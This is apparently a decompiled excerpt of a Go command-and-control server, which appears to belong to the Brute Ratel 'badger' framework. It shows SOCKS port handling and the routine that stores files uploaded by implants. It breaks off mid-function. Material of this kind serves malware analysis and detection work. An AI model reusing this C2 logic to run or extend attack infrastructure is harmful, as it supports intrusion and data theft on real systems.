  v436 = *(_QWORD *)v971[0];
  if ( *(RTYPE **)v971[1] != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*(_QWORD *)v971[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v777 = *(_QWORD *)(v971[0] + 8LL);
  v920 = v436;
  v437 = *(_QWORD *)(v971[1] + 8LL);
  memset(v970, 0, sizeof(v970));
  runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v437, v970);
  for ( j = v865; ; j = v865 )
  {
    if ( v970[0] == 0 )
    {
      runtime.mapiternext(v971);
      goto LABEL_1059;
    }
    if ( *(_QWORD *)(v970[0] + 8LL) == 10 )
    {
      if ( **(_QWORD **)v970[0] == 0x6F705F736B636F73LL )
      {
        if ( *(_WORD *)(*(_QWORD *)v970[0] + 8LL) == 29810 )
        {
          if ( *(RTYPE **)v970[1] != &RTYPE_string )
            runtime.panicdottypeE(*(_QWORD *)v970[1], &RTYPE_string, &`RTYPE_interface {}`);
          v448 = *(_QWORD **)(v970[1] + 8LL);
          v449 = v448[1];
          v450 = j[3] == v449 ? runtime.memequal(*v448, j[2], v449) : 0;
        }
        else
        {
          v450 = 0;
        }
      }
      else
      {
        v450 = 0;
      }
    }
    else
    {
      v450 = 0;
    }
    if ( v450 != 0 )
      break;
    runtime.mapiternext(v970);
  }
  v451 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
  if ( (_DWORD)v451 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898F0, v451);
  v1201 = runtime.concatstring3(0, "(err - this port is already used for socks by '", 47, v920, v777, &unk_84BFFF, 2);
  v654 = 0;
  v953 = v1201;
  runtime.deferreturn(v1201._0, v1201._1, v452, v453, v454, v455, v456, v457, v458);
  result._0 = v654;
  result._2 = v953._1;
  result._1 = v953._0;
  return result;
}


/* ---- main.parse_bgr_cmd.func1  @ ./brute_badger_api.go:1235  ---- */
// main.parse_bgr_cmd.func1
__int64 __golang main.parse_bgr_cmd.func1(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Do you have the necessary permissions to write to /tmp/?", 56);
}


/* ---- main.parse_bgr_cmd.func2  @ ./brute_badger_api.go:1238  ---- */


/* ---- main.parse_bgr_cmd.func3  @ ./brute_badger_api.go:1240  ---- */
// main.parse_bgr_cmd.func3
__int64 __golang main.parse_bgr_cmd.func3(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Do you have the necessary permissions to write to /tmp/?", 56);
}


/* ---- main.parse_bgr_cmd.func4  @ ./brute_badger_api.go:1253  ---- */
// main.parse_bgr_cmd.func4
__int64 __golang main.parse_bgr_cmd.func4(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Do you have the necessary permissions to write to /tmp/?", 56);
}


/* ---- main.parse_bgr_cmd.func5  @ ./brute_badger_api.go:1257  ---- */


/* ---- main.parse_bgr_cmd.func6  @ ./brute_badger_api.go:1259  ---- */
// main.parse_bgr_cmd.func6
__int64 __golang main.parse_bgr_cmd.func6(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Do you have the necessary permissions to write to /tmp/?", 56);
}


/* ---- main.parse_bgr_cmd.func7  @ ./brute_badger_api.go:1269  ---- */


/* ---- main.parse_bgr_cmd.func8  @ ./brute_badger_api.go:1273  ---- */


/* ---- main.parse_bgr_cmd.func9  @ ./brute_badger_api.go:1283  ---- */


/* ---- main.parse_bgr_cmd.func10  @ ./brute_badger_api.go:1287  ---- */


/* ---- main.parse_bgr_cmd.func11  @ ./brute_badger_api.go:1456  ---- */


/* ---- main.parse_bgr_cmd.func12  @ ./brute_badger_api.go:1472  ---- */


/* ---- main.br_set_bgr_upload  @ ./brute_badger_api.go:1884  ---- */
// main.br_set_bgr_upload
__int64 __golang main.br_set_bgr_upload(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  RTYPE *v13; // rdx
  char v14; // al
  RTYPE *v15; // rdx
  RTYPE *v16; // rdx
  signed __int64 *v17; // rdx
  __int64 v18; // rsi
  __int64 v19; // rax
  double v20; // xmm0_8
  void *v21; // rax
  _QWORD *v22; // rax
  __int64 v23; // rdx
  void **v24; // r11
  _QWORD *v25; // rax
  __int64 v26; // rdx
  void **v27; // r11
  _QWORD *v28; // rax
  __int64 v29; // rsi
  void **v30; // r11
  _QWORD *v31; // rax
  void *v32; // rdx
  void **v33; // r11
  __int64 v34; // rbx
  __int64 v35; // rcx
  __int64 v36; // rax
  uint8 *v37; // rcx
  void **v38; // r11
  __int64 *v39; // rdx
  __int64 v40; // rdi
  __int64 v41; // rdx
  __int64 v42; // rsi
  __int64 v43; // rax
  __int64 v44; // rdi
  uint8 *v45; // rcx
  void **v46; // r11
  __int64 v47; // rcx
  os.File *v48; // rcx
  os.File *v49; // rax
  unsigned __int32 v50; // edx
  __int64 v51; // rax
  __int64 v52; // rbx
  uint8 *v53; // rcx
  void **v54; // r11
  __int64 v55; // rax
  __int64 v56; // rbx
  double v57; // xmm0_8
  __int64 v58; // rax
  __int64 v59; // rcx
  uint8 *v60; // rcx
  void **v61; // r11
  __int64 v62; // rax
  _QWORD *v63; // rax
  void *v64; // rcx
  void **v65; // r11
  __int64 v66; // rbx
  __int64 v67; // rax
  __int64 v68; // rax
  _QWORD *v69; // rax
  void *v70; // rsi
  void **v71; // r11
  __int64 v72; // rax
  unsigned __int32 v73; // ecx
  _QWORD *v74; // rax
  __int64 v75; // rdx
  void **v76; // r11
  _QWORD *v77; // rax
  __int64 v78; // rcx
  void **v79; // r11
  _QWORD *v80; // rax
  __int64 v81; // rdx
  void **v82; // r11
  _QWORD *v83; // rax
  __int64 v84; // rsi
  void **v85; // r11
  _QWORD *v86; // rax
  __int64 v87; // rcx
  void **v88; // r11
  __int64 v89; // rbx
  __int64 v90; // rax
  __int64 v91; // rax
  uint8 *v92; // rcx
  void **v93; // r11
  __int64 v94; // rax
  __int64 v95; // rax
  __int64 result; // rax
  `*os.file` *v97; // rax
  void *tab; // rbx
  char v99; // [rsp+0h] [rbp-1C2h]
  __int64 v100; // [rsp+12h] [rbp-1B0h]
  RTYPE *v101; // [rsp+1Ah] [rbp-1A8h]
  RTYPE *v102; // [rsp+22h] [rbp-1A0h]
  RTYPE *v103; // [rsp+2Ah] [rbp-198h]
  RTYPE *v104; // [rsp+32h] [rbp-190h] BYREF
  double v105; // [rsp+3Ah] [rbp-188h]
  __int64 v106; // [rsp+42h] [rbp-180h]
  double v107; // [rsp+4Ah] [rbp-178h]
  signed __int64 v108; // [rsp+52h] [rbp-170h]
  signed __int64 v109; // [rsp+5Ah] [rbp-168h]
  signed __int64 v110; // [rsp+62h] [rbp-160h]
  signed __int64 v111; // [rsp+6Ah] [rbp-158h]
  __int64 v112; // [rsp+72h] [rbp-150h]
  __int64 v113; // [rsp+7Ah] [rbp-148h]
  __int64 v114; // [rsp+82h] [rbp-140h]
  __int64 v115; // [rsp+8Ah] [rbp-138h]
  __int64 v116; // [rsp+92h] [rbp-130h]
  __int64 v117; // [rsp+9Ah] [rbp-128h]
  `*os.file` *v118; // [rsp+A2h] [rbp-120h]
  __int64 v119; // [rsp+AAh] [rbp-118h]
  __int64 v120; // [rsp+B2h] [rbp-110h]
  __int64 v121; // [rsp+BAh] [rbp-108h]
  double *v122; // [rsp+C2h] [rbp-100h]
  __int64 *v123; // [rsp+CAh] [rbp-F8h]
  signed __int64 *v124; // [rsp+D2h] [rbp-F0h]
  void *v125; // [rsp+DAh] [rbp-E8h]
  void *v126; // [rsp+E2h] [rbp-E0h]
  __int64 *v127; // [rsp+EAh] [rbp-D8h]
  `[]uint8` v128; // [rsp+F2h] [rbp-D0h]
  void *data; // [rsp+10Ah] [rbp-B8h]
  __int64 v130; // [rsp+112h] [rbp-B0h]
  __int64 v131; // [rsp+11Ah] [rbp-A8h]
  __int64 v132; // [rsp+122h] [rbp-A0h]
  __int64 v133; // [rsp+12Ah] [rbp-98h]
  void *v134; // [rsp+132h] [rbp-90h]
  __int64 v135; // [rsp+13Ah] [rbp-88h]
  __int64 v136; // [rsp+142h] [rbp-80h]
  void *v137; // [rsp+14Ah] [rbp-78h]
  os.File *v138; // [rsp+152h] [rbp-70h]
  uint8 *v139; // [rsp+15Ah] [rbp-68h]
  __int64 v140; // [rsp+162h] [rbp-60h]
  __int64 v141; // [rsp+16Ah] [rbp-58h]
  __int64 v142; // [rsp+172h] [rbp-50h]
  __int64 v143; // [rsp+17Ah] [rbp-48h]
  _QWORD v144[2]; // [rsp+182h] [rbp-40h] BYREF
  __int128 v145; // [rsp+192h] [rbp-30h] BYREF
  __int128 v146; // [rsp+1A2h] [rbp-20h]
  __int64 (**v147)(void); // [rsp+1B2h] [rbp-10h]
  __int64 v148; // [rsp+1CAh] [rbp+8h]
  __int64 v149; // [rsp+1D2h] [rbp+10h]
  __int64 v150; // [rsp+1D2h] [rbp+10h]
  __int64 v151; // [rsp+1DAh] [rbp+18h]
  __int64 v152; // [rsp+1DAh] [rbp+18h]
  __int64 v153; // [rsp+1E2h] [rbp+20h]
  __int64 v154; // [rsp+1EAh] [rbp+28h]
  `struct { F uintptr; .autotmp_110 string }` *v155; // 0:rax.8
  `struct { F uintptr; .autotmp_112 string }` *v156; // 0:rax.8
  `struct { F uintptr; .autotmp_114 string }` *v157; // 0:rax.8
  `struct { F uintptr; .autotmp_117 string }` *v158; // 0:rax.8
  `struct { F uintptr; .autotmp_116 string }` *v159; // 0:rax.8
  __QWORD__BYTE v160; // 0:kr00_16.16
  __QWORD__BYTE v161; // 0:kr10_16.16
  __QWORD__BYTE v162; // 0:kr20_16.16
  __QWORD__BYTE v163; // 0:kr30_16.16
  _2__QWORDs v164; // 0:kr40_16.16
  __QWORD__BYTE v165; // 0:kr50_16.16
  __QWORD__BYTE v166; // 0:kr60_16.16
  _2__QWORDs v167; // 0:kr70_16.16
  _2__QWORDs v168; // 0:kr80_16.16
  _2__QWORDs v169; // 0:kr90_16.16
  __QWORD__BYTE v170; // 0:krB0_16.16
  _2__QWORDs v171; // 0:krE0_16.16
  _2__QWORDs v172; // 0:krF0_16.16
  _2__QWORDs v173; // 0:kr100_16.16
  _2__QWORDs v174; // 0:kr110_16.16
  error v175; // 0:kr128_16.16
  _2__QWORDs v176; // 0:kr140_16.16
  _2__QWORDs v177; // 0:kr150_16.16
  _2__QWORDs v178; // 0:kr160_16.16
  __QWORD__BYTE v179; // 0:kr170_16.16
  _2__QWORDs v180; // 0:kr180_16.16
  __QWORD__BYTE v181; // 0:kr190_16.16
  _2__QWORDs v182; // 0:kr1A0_16.16
  __QWORD__BYTE v183; // 0:kr1B0_16.16
  __QWORD__BYTE v184; // 0:kr1C0_16.16
  _2__QWORDs v185; // 0:kr1D0_16.16
  _2__QWORDs v186; // 0:kr1E0_16.16
  _2__QWORDs v187; // 0:kr1F0_16.16
  _4__QWORDs v188; // 0:krC0_32.32
  _4__QWORDs v189; // 0:kr200_32.32
  `[]uint8` v190; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&v104 <= *(_QWORD *)(v5 + 16) )
  {
    v148 = a1;
    v150 = a2;
    v152 = a3;
    v153 = a4;
    v154 = a5;
    runtime.morestack_noctxt();
    a1 = v148;
    a2 = v150;
    a3 = v152;
    a4 = v153;
    a5 = v154;
  }
  v147 = nullptr;
  v149 = a2;
  v143 = a4;
  v142 = a5;
  v116 = a1;
  v151 = a3;
  v119 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v119, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v119, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v141 = runtime.convT64(v116);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v119, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v141;
    *v12 = (void *)v141;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v141;
  }
  v10[1] = v11;
  v160 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v142, "badger", 6);
  v13 = *(RTYPE **)v160._0;
  if ( v160._1 == 0 )
  {
    v14 = 0;
    goto LABEL_148;
  }
  v127 = *(__int64 **)(v160._0 + 8LL);
  v104 = v13;
  v161 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v142, &unk_84C003, 2);
  v15 = *(RTYPE **)v161._0;
  if ( v161._1 == 0 )
  {
    v14 = 0;
    goto LABEL_148;
  }
  v123 = *(__int64 **)(v161._0 + 8LL);
  v102 = v15;
  v162 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v142, "file_name", 9);
  v16 = *(RTYPE **)v162._0;
  if ( v162._1 == 0 )
  {
    v14 = 0;
    goto LABEL_148;
  }
  v124 = *(signed __int64 **)(v162._0 + 8LL);
  v103 = v16;
  v163 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v142, "file_path", 9);
  if ( v163._1 == 0 )
  {
    v14 = 0;
    goto LABEL_148;
  }
  if ( v104 != &RTYPE_string )
    runtime.panicdottypeE(v104, &RTYPE_string, &`RTYPE_interface {}`);
  if ( v102 != &RTYPE_string )
    runtime.panicdottypeE(v102, &RTYPE_string, &`RTYPE_interface {}`);
  if ( v103 != &RTYPE_string )
    runtime.panicdottypeE(v103, &RTYPE_string, &`RTYPE_interface {}`);
  if ( *(RTYPE **)v163._0 != &RTYPE_string )
    runtime.panicdottypeE(*(_QWORD *)v163._0, &RTYPE_string, &`RTYPE_interface {}`);
  v17 = *(signed __int64 **)(v163._0 + 8LL);
  v121 = *v123;
  v18 = v123[1];
  v100 = v18;
  v128.cap = *v124;
  v111 = v124[1];
  v135 = *v127;
  v115 = v127[1];
  v128.len = *v17;
  v110 = v17[1];
  v164 = runtime.concatstring4(0, "uploads/", 8, v121, v18, &unk_910A98, 1, v128.cap, v111);
  v120 = v164._0;
  v165 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v142, "file_size", 9);
  if ( v165._1 != 0 )
  {
    v122 = *(double **)(v165._0 + 8LL);
    v101 = *(RTYPE **)v165._0;
    v19 = runtime.makemap_small(*(_QWORD *)v165._0);
    if ( v101 == &RTYPE_float64 )
      v20 = *v122;
    else
      v20 = 0.0;
    v134 = (void *)v19;
    v107 = v20;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v166 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59010, v135, v115);
    if ( v166._1 != 0 )
    {
      if ( *(RTYPE **)v166._0 != &`RTYPE_map[string]interface {}` )
        runtime.panicdottypeE(*(_QWORD *)v166._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      v21 = *(void **)(v166._0 + 8LL);
    }
    else
    {
      v21 = v134;
    }
    v134 = v21;
    v140 = runtime.makemap_small(v21);
    v141 = runtime.convTstring(v128.cap, v111);
    v22 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v140, "file_name", 9);
    *v22 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v24 = runtime.gcWriteBarrier2();
      v23 = v141;
      *v24 = (void *)v141;
      v24[1] = (void *)v22[1];
    }
    else
    {
      v23 = v141;
    }
    v22[1] = v23;
    v141 = runtime.convT64((__int64)v107);
    v25 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v140, "file_size", 9);
    *v25 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v27 = runtime.gcWriteBarrier2();
      v26 = v141;
      *v27 = (void *)v141;
      v27[1] = (void *)v25[1];
    }
    else
    {
      v26 = v141;
    }
    v25[1] = v26;
    v28 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v134, v121, v100);
    *v28 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v30 = runtime.gcWriteBarrier2();
      v29 = v140;
      *v30 = (void *)v140;
      v30[1] = (void *)v28[1];
    }
    else
    {
      v29 = v140;
    }
    v28[1] = v29;
    v31 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59010, v135, v115);
    *v31 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v33 = runtime.gcWriteBarrier2();
      v32 = v134;
      *v33 = v134;
      v33[1] = (void *)v31[1];
    }
    else
    {
      v32 = v134;
    }
    v31[1] = v32;
    v34 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v34 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v34);
    v167 = os.OpenFile(v120, v164._1, 578, 438);
    v97 = (`*os.file` *)v167._0;
    if ( v167._1 != 0 )
    {
      v118 = (`*os.file` *)v167._0;
      v117 = v35;
      v145 = 0;
      v146 = 0;
      v168 = runtime.concatstring2(0, "uploads/", 8, v128.cap, v111);
      v36 = runtime.convTstring(v168._0, v168._1);
      *(_QWORD *)&v145 = &RTYPE_string;
      *((_QWORD *)&v145 + 1) = v36;
      *(_QWORD *)&v146 = *(_QWORD *)(v167._1 + 8LL);
      *((_QWORD *)&v146 + 1) = v117;
      v169 = fmt.Sprintf("Error creating file: %s: %v", 27, &v145, 2, 2);
      v116 = v169._1;
      v139 = (uint8 *)v169._0;
      v155 = (`struct { F uintptr; .autotmp_110 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_110 string }`);
      v155->.F = (uintptr)main.br_set_bgr_upload.func1;
      v155->.autotmp_110.len = v116;
      if ( dword_B89DB0 != 0 )
      {
        v38 = runtime.gcWriteBarrier1();
        v37 = v139;
        *v38 = v139;
      }
      else
      {
        v37 = v139;
      }
      v155->.autotmp_110.str = v37;
      runtime.newproc(v155);
      v97 = v118;
    }
    if ( v97 != nullptr )
      `os.(*file).close`(*v97);
    v14 = 0;
    goto LABEL_148;
  }
  v170 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v142, "bytes_read", 10);
  if ( v170._1 == 0 )
  {
    v179 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v142, "total_bytes_read", 16);
    if ( v179._1 == 0 )
    {
LABEL_146:
      v14 = 0;
      goto LABEL_148;
    }
    if ( *(RTYPE **)v179._0 == &RTYPE_float64 )
      v57 = **(double **)(v179._0 + 8LL);
    else
      v57 = 0.0;
    v105 = v57;
    v189 = os.Stat(v120, v164._1);
    if ( v189._2 != 0 )
    {
      v112 = v189._2;
      v130 = v189._3;
      v145 = 0;
      v146 = 0;
      v58 = runtime.convTstring(v120, v164._1);
      *(_QWORD *)&v145 = &RTYPE_string;
      *((_QWORD *)&v145 + 1) = v58;
      v59 = v112;
      if ( v112 != 0 )
        v59 = *(_QWORD *)(v112 + 8);
      *(_QWORD *)&v146 = v59;
      *((_QWORD *)&v146 + 1) = v130;
      v180 = fmt.Sprintf("Error reading file: %s: %v", 26, &v145, 2, 2);
      v116 = v180._1;
      v139 = (uint8 *)v180._0;
      v158 = (`struct { F uintptr; .autotmp_117 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_115 string }`);
      v158->.F = (uintptr)main.br_set_bgr_upload.func6;
      v158->.autotmp_117.len = v116;
      if ( dword_B89DB0 == 0 )
      {
        v60 = v139;
LABEL_94:
        v158->.autotmp_117.str = v60;
        runtime.newproc(v158);
        goto LABEL_146;
      }
    }
    else
    {
      v106 = (__int64)v105;
      v62 = (*(__int64 (__golang **)(_QWORD))(v189._0 + 56LL))(v189._1);
      if ( v62 == v106 )
      {
        v133 = runtime.makemap_small(v62);
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v183 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59010, v135, v115);
        if ( v183._1 != 0 )
        {
          if ( *(RTYPE **)v183._0 != &`RTYPE_map[string]interface {}` )
            runtime.panicdottypeE(*(_QWORD *)v183._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
          v125 = *(void **)(v183._0 + 8LL);
          runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, v125, v121, v100);
          v69 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59010, v135, v115);
          *v69 = &`RTYPE_map[string]interface {}`;
          if ( dword_B89DB0 != 0 )
          {
            v71 = runtime.gcWriteBarrier2();
            v70 = v125;
            *v71 = v125;
            v71[1] = (void *)v69[1];
          }
          else
          {
            v70 = v125;
          }
          v69[1] = v70;
        }
        v184 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59018, v135, v115);
        if ( v184._1 != 0 )
        {
          if ( *(RTYPE **)v184._0 != &`RTYPE_map[string]interface {}` )
            runtime.panicdottypeE(*(_QWORD *)v184._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
          v72 = *(_QWORD *)(v184._0 + 8LL);
        }
        else
        {
          v72 = v133;
        }
        v133 = v72;
        v73 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( v73 != 0 )
          v72 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v73);
        v136 = runtime.makemap_small(v72);
        v141 = runtime.convTstring(v128.cap, v111);
        v74 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v136, "file_name", 9);
        *v74 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v76 = runtime.gcWriteBarrier2();
          v75 = v141;
          *v76 = (void *)v141;
          v76[1] = (void *)v74[1];
        }
        else
        {
          v75 = v141;
        }
        v74[1] = v75;
        v141 = runtime.convT64(v106);
        v77 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v136, "file_size", 9);
        *v77 = &RTYPE_int64;
        if ( dword_B89DB0 != 0 )
        {
          v79 = runtime.gcWriteBarrier2();
          v78 = v141;
          *v79 = (void *)v141;
          v79[1] = (void *)v77[1];
        }
        else
        {
          v78 = v141;
        }
        v77[1] = v78;
        v141 = runtime.convTstring(v149, v151);
        v80 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v136, "user_name", 9);
        *v80 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v82 = runtime.gcWriteBarrier2();
          v81 = v141;
          *v82 = (void *)v141;
          v82[1] = (void *)v80[1];
        }
        else
        {
          v81 = v141;
        }
        v80[1] = v81;
        v83 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v133, v121, v100);
        *v83 = &`RTYPE_map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v85 = runtime.gcWriteBarrier2();
          v84 = v136;
          *v85 = (void *)v136;
          v85[1] = (void *)v83[1];
        }
        else
        {
          v84 = v136;
        }
        v83[1] = v84;
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v86 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59018, v135, v115);
        *v86 = &`RTYPE_map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v88 = runtime.gcWriteBarrier2();
          v87 = v133;
          *v88 = (void *)v133;
          v88[1] = (void *)v86[1];
        }
        else
        {
          v87 = v133;
        }
        v86[1] = v87;
        v89 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v89 != 0 )
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v89);
        v145 = 0;
        v146 = 0;
        v90 = runtime.convTstring(v120, v164._1);
        *(_QWORD *)&v145 = &RTYPE_string;
        *((_QWORD *)&v145 + 1) = v90;
        v91 = runtime.convTstring(v135, v115);
        *(_QWORD *)&v146 = &RTYPE_string;
        *((_QWORD *)&v146 + 1) = v91;
        v185 = fmt.Sprintf("File uploaded to server (%s) [%s]", 33, &v145, 2, 2);
        v116 = v185._1;
        v139 = (uint8 *)v185._0;
        v159 = (`struct { F uintptr; .autotmp_116 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_116 string }`);
        v159->.F = (uintptr)main.br_set_bgr_upload.func7;
        v159->.autotmp_116.len = v116;
        if ( dword_B89DB0 != 0 )
        {
          v93 = runtime.gcWriteBarrier1();
          v92 = v139;
          *v93 = v139;
        }
        else
        {
          v92 = v139;
        }
        v159->.autotmp_116.str = v92;
        runtime.newproc(v159);
        v145 = 0;
        v146 = 0;
        v94 = runtime.convTstring(v149, v151);
        *(_QWORD *)&v145 = &RTYPE_string;
        *((_QWORD *)&v145 + 1) = v94;
        v186 = runtime.concatstring2(0, "upload ", 7, v128.len, v110);
        v95 = runtime.convTstring(v186._0, v186._1);
        *(_QWORD *)&v146 = &RTYPE_string;
        *((_QWORD *)&v146 + 1) = v95;
        v187 = fmt.Sprintf("[input] %s => %s", 16, &v145, 2, 2);
        main.badger_logger(v187._0, v187._1, v135, v115, 1);
        goto LABEL_146;
      }
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v181 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59010, v135, v115);
      if ( v181._1 != 0 )
      {
        if ( *(RTYPE **)v181._0 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(*(_QWORD *)v181._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v126 = *(void **)(v181._0 + 8LL);
        runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, v126, v121, v100);
        v63 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59010, v135, v115);
        *v63 = &`RTYPE_map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v65 = runtime.gcWriteBarrier2();
          v64 = v126;
          *v65 = v126;
          v65[1] = (void *)v63[1];
        }
        else
        {
          v64 = v126;
        }
        v63[1] = v64;
      }
      v66 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v66 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v66);
      v145 = 0;
      v146 = 0;
      v67 = runtime.convTstring(v120, v164._1);
      *(_QWORD *)&v145 = &RTYPE_string;
      *((_QWORD *)&v145 + 1) = v67;
      v68 = runtime.convTstring(v135, v115);
      *(_QWORD *)&v146 = &RTYPE_string;
      *((_QWORD *)&v146 + 1) = v68;
      v182 = fmt.Sprintf("Incomplete file upload (%s). Rerun the upload command again (%s)", 64, &v145, 2, 2);
      v116 = v182._1;
      v139 = (uint8 *)v182._0;
      v158 = (`struct { F uintptr; .autotmp_117 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_117 string }`);
      v158->.F = (uintptr)main.br_set_bgr_upload.func8;
      v158->.autotmp_117.len = v116;
      if ( dword_B89DB0 == 0 )
      {
